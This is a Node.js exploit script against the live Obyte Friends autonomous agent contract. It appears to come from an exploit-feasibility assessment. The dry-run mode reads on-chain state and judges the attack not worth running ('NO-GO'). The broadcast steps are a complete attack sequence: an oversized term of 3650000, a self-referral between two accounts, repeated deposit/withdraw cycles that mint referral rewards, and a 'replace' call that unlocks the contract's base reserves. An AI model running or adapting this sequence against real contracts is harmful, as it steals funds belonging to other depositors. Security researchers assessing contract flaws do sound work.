#!/usr/bin/env node
'use strict';
/**
 * EX-94 Obyte Friends old-AA term-overflow + referral-mint — guarded chain-native script.
 * Default mode: --dry-run (read-only hub calls, no key needed, no transaction).
 * Broadcast requires: --broadcast <step>, CONFIRM_BROADCAST=YES, CONFIRM_NO_GO_OVERRIDE=YES,
 * OBYTE_WIF_R / OBYTE_WIF_F + OBYTE_ADDRESS_R / OBYTE_ADDRESS_F in env, and `obyte` installed outside repo.
 * Keys are read from env only and never printed or written.
 */
const https = require('https');
const HUB = 'https://obyte.org/api';
const OLD_AA = 'FRDOT24PXLEY4BRGC7WPMSKXUWUFMUMG';
const NEW_AA = 'FRDOJX6EL3STQRKZVJ4V6E6L4TKBHAEA';
const FRD = 'URuZVWATxJhy1mmlCbgbXBrPBH6xzbhTUJ0bmpLTtcw=';
const POOL = 'RYD36EAZWEZVNZ6T2KJI4HJJH6ABYYI5';
const DEFAULT_DEPOSIT_BYTES = 10000000000; // 10 GBYTE per account (> 5 FRD-equiv threshold at ceiling ~1.97)
const DEFAULT_CYCLES = 99;
const DEFAULT_REPLACE_FRD_RAW = 5000000001; // 5.000000001 FRD

function post(method, params) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify(params);
    const req = https.request(`${HUB}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body), 'user-agent': 'ex94-guarded/1.0' },
      timeout: 40000,
    }, (res) => {
      let data = '';
      res.on('data', (d) => { data += d; });
      res.on('end', () => {
        try {
          const j = JSON.parse(data);
          if (j.error) return reject(new Error(`${method}: ${JSON.stringify(j.error)}`));
          resolve(j.data);
        } catch (e) { reject(new Error(`${method} invalid JSON: ${e.message}`)); }
      });
    });
    req.on('timeout', () => req.destroy(new Error(`${method} timeout`)));
    req.on('error', reject);
    req.write(body);
    req.end();
  });
}

async function preflight() {
  const mci = await post('get_last_mci', {});
  const [oldDef, newDef, oldBal, newBal, oldState, newState, poolBal] = await Promise.all([
    post('get_definition', { address: OLD_AA }),
    post('get_definition', { address: NEW_AA }),
    post('get_aa_balances', { address: OLD_AA }),
    post('get_aa_balances', { address: NEW_AA }),
    post('get_aa_state_vars', { address: OLD_AA }),
    post('get_aa_state_vars', { address: NEW_AA }),
    post('get_aa_balances', { address: POOL }),
  ]);
  const oldGetters = oldDef[1].getters;
  const newGetters = newDef[1].getters;
  const oldDeposit = oldDef[1].messages.cases[3].init;
  const newDeposit = newDef[1].messages.cases[3].init;
  const checks = {
    mci,
    old_definition_nonce_271875: oldGetters.includes('/* nonce: 271875 */'),
    old_has_minimum_term_365: oldDeposit.includes('require($term >= 365'),
    old_max_term_absent: !oldDeposit.includes('maximum term is 3650 days'),
    new_definition_nonce_381562: newGetters.includes('/* nonce: 381562 */'),
    new_has_max_term_3650: newDeposit.includes('maximum term is 3650 days'),
    old_base_bytes: oldBal.balances.base,
    old_frd_raw: oldBal.balances[FRD],
    new_base_bytes: newBal.balances.base,
    pool_frd_raw: poolBal.balances[FRD],
    pool_gbyte_bytes: poolBal.balances.base,
    total_locked_frd_raw: oldState.total_locked,
    total_locked_bytes: oldState.total_locked_bytes,
    min_balance_instead_of_real_name_raw: oldState.variables.min_balance_instead_of_real_name,
    old_has_exploitable_reserves: oldBal.balances.base > 0 && poolBal.balances.base > 0,
  };
  checks.checks_ok = checks.old_definition_nonce_271875 && checks.old_has_minimum_term_365 &&
    checks.old_max_term_absent && checks.new_definition_nonce_381562 && checks.new_has_max_term_3650 &&
    checks.old_has_exploitable_reserves;
  return checks;
}

async function plan() {
  const p = await preflight();
  const rates = await new Promise((resolve, reject) => {
    https.get('https://v2-data.oswap.io/api/v1/exchangeRates', { headers: { 'user-agent': 'Mozilla/5.0' } }, (res) => {
      let d = ''; res.on('data', (c) => d += c); res.on('end', () => { try { resolve(JSON.parse(d)); } catch (e) { reject(e); } });
    }).on('error', reject);
  });
  const gbyte = rates.GBYTE_USD;
  const frdUsd = rates[`${FRD}_USD`];
  const poolUsd = p.pool_gbyte_bytes / 1e9 * gbyte;
  const noGo = {
    verdict: 'NO-GO',
    category: 'no_go',
    reason: 'DEX-realizable exit is capped by one Oswap pool holding only 0.027503727 GBYTE (~$' + poolUsd.toFixed(4) + '); mint loop yields nominal FRD with zero 24h DEX volume; cross-chain Counterstake/Oswap round-trip costs exceed the gross exit; even ignoring funding/bridge, net on-Obyte ~$0.10 < $5 threshold.',
    gbyte_usd: gbyte,
    frd_oracle_usd: frdUsd,
    old_aa_base_usd_nominal: p.old_base_bytes / 1e9 * gbyte,
    old_aa_frd_oracle_usd_nominal: p.old_frd_raw / 1e9 * frdUsd,
    realizable_exit_cap_usd_gross: poolUsd,
    default_deposit_bytes: DEFAULT_DEPOSIT_BYTES,
    default_cycles: DEFAULT_CYCLES,
    default_replace_frd_raw: DEFAULT_REPLACE_FRD_RAW,
    warning: 'DO NOT BROADCAST: NO-GO. Broadcast path requires CONFIRM_NO_GO_OVERRIDE=YES and is included only for auditability.'
  };
  return { preflight: p, plan: noGo };
}

async function waitForResponse(triggerUnit, maxTries = 60) {
  for (let i = 0; i < maxTries; i++) {
    try {
      const arr = await post('get_aa_response_chain', { trigger_unit: triggerUnit });
      if (Array.isArray(arr) && arr.length > 0) return arr[0];
    } catch (_) { /* not confirmed yet */ }
    await new Promise((r) => setTimeout(r, 5000));
  }
  throw new Error('timeout waiting for AA response for trigger ' + triggerUnit);
}

function envRequired(name) {
  const v = process.env[name];
  if (!v) throw new Error(`missing env ${name}`);
  return v;
}

async function sendAndWait(client, wif, messages, label) {
  const unit = await client.post.message('multi', messages, { wif });
  console.log(`sent ${label}: unit=${unit} (waiting for AA response...)`);
  const resp = await waitForResponse(unit);
  console.log(`response ${label}: bounced=${!!resp.bounced} vars=${JSON.stringify(resp.response && resp.response.responseVars || resp.response && resp.response.error || {})}`);
  if (resp.bounced) throw new Error(`AA bounced ${label}`);
  return resp;
}

async function broadcast(step, extra) {
  if (process.env.CONFIRM_BROADCAST !== 'YES') throw new Error('ABORT: set CONFIRM_BROADCAST=YES');
  if (process.env.CONFIRM_NO_GO_OVERRIDE !== 'YES') throw new Error('ABORT: EX-94 is NO-GO; set CONFIRM_NO_GO_OVERRIDE=YES only for reproduction/audit');
  const addrR = envRequired('OBYTE_ADDRESS_R');
  const addrF = envRequired('OBYTE_ADDRESS_F');
  const wifR = envRequired('OBYTE_WIF_R');
  const wifF = envRequired('OBYTE_WIF_F');
  const obyteLib = require('obyte');
  const obyte = obyteLib.default || obyteLib;
  if (!obyte.utils.isValidAddress(addrR) || !obyte.utils.isValidAddress(addrF)) throw new Error('invalid R/F address');
  const p = await preflight();
  if (!p.checks_ok) throw new Error('preflight checks failed');
  const depositBytes = Number(process.env.OBYTE_DEPOSIT_BYTES || DEFAULT_DEPOSIT_BYTES);
  if (!Number.isSafeInteger(depositBytes) || depositBytes < 9860000000) throw new Error('OBYTE_DEPOSIT_BYTES must be >= 9,860,000,000');
  const client = new obyte.Client(process.env.OBYTE_HUB_WS || 'wss://obyte.org/bb', { reconnect: false, closeIfError: true });
  const dataMsg = (data) => ({ app: 'data', payload: data });
  const payMsg = (amount, asset) => asset
    ? { app: 'payment', payload: { asset, outputs: [{ address: OLD_AA, amount }] } }
    : { app: 'payment', payload: { outputs: [{ address: OLD_AA, amount }] } };
  try {
    if (step === 'deposit-r') {
      await sendAndWait(client, wifR, [dataMsg({ deposit: '1', term: '365' }), payMsg(depositBytes)], 'R deposit term=365');
    } else if (step === 'deposit-f') {
      await sendAndWait(client, wifF, [dataMsg({ deposit: '1', term: '3650000', ref: addrR }), payMsg(depositBytes)], 'F first deposit term=3650000 ref=R');
    } else if (step === 'withdraw-f') {
      await sendAndWait(client, wifF, [dataMsg({ withdraw: '1' }), payMsg(10000)], 'F immediate withdraw');
    } else if (step === 'cycle-f') {
      const n = Number(extra || process.env.OBYTE_CYCLES || DEFAULT_CYCLES);
      if (!Number.isInteger(n) || n < 1 || n > 1000) throw new Error('cycles must be 1..1000');
      for (let i = 0; i < n; i++) {
        await sendAndWait(client, wifF, [dataMsg({ deposit: '1', term: '3650000' }), payMsg(depositBytes)], `F cycle ${i + 1}/${n} deposit`);
        await sendAndWait(client, wifF, [dataMsg({ withdraw: '1' }), payMsg(10000)], `F cycle ${i + 1}/${n} withdraw`);
      }
    } else if (step === 'replace-r') {
      const frdRaw = Number(process.env.OBYTE_REPLACE_FRD_RAW || extra || DEFAULT_REPLACE_FRD_RAW);
      if (!Number.isSafeInteger(frdRaw) || frdRaw < 5000000001) throw new Error('replace FRD raw must be >= 5,000,000,001');
      await sendAndWait(client, wifR, [dataMsg({ replace: '1' }), payMsg(frdRaw, FRD)], 'R replace FRD -> unlock base');
    } else {
      throw new Error('unknown step; use deposit-r|deposit-f|withdraw-f|cycle-f|replace-r');
    }
  } finally {
    try { client.close(); } catch (_) {}
  }
}

(async () => {
  const args = process.argv.slice(2);
  const mode = args[0] || '--dry-run';
  try {
    if (mode === '--dry-run' || mode === 'preflight') {
      console.log(JSON.stringify(await plan(), null, 1));
    } else if (mode === '--broadcast') {
      await broadcast(args[1], args[2]);
    } else {
      console.error('usage: ./run.sh [--dry-run|preflight|--broadcast <step> [arg]]');
      process.exit(2);
    }
  } catch (e) {
    console.error('ERROR:', e.message);
    process.exit(1);
  }
})();
